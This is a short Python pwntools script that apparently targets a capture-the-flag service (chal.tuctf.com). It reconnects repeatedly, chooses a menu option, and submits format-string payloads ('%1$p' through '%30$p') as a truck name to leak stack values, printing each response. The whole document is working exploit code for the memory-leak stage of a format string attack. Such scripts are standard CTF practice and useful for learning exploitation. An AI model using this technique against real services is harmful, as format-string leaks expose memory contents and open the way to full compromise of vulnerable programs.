
from pwn import *

HOST, PORT = "chal.tuctf.com", 30008
context.log_level = "error"

for pos in range(1, 31):
    io = remote(HOST, PORT)

    try:
        io.recvuntil(b"> ")
        io.sendline(b"1")
        io.recvuntil(b"Truck name: ")

        payload = f"%{pos}$p".encode()
        io.sendline(payload)

        io.recvuntil(b"> ")
        io.sendline(b"2")

        data = io.recvuntil(b"> ", timeout=3)
        print(f"[{pos}] {data.decode(errors='replace')}")

    except EOFError:
        print(f"[{pos}] Connexion fermée prématurément")
    finally:
        io.close()
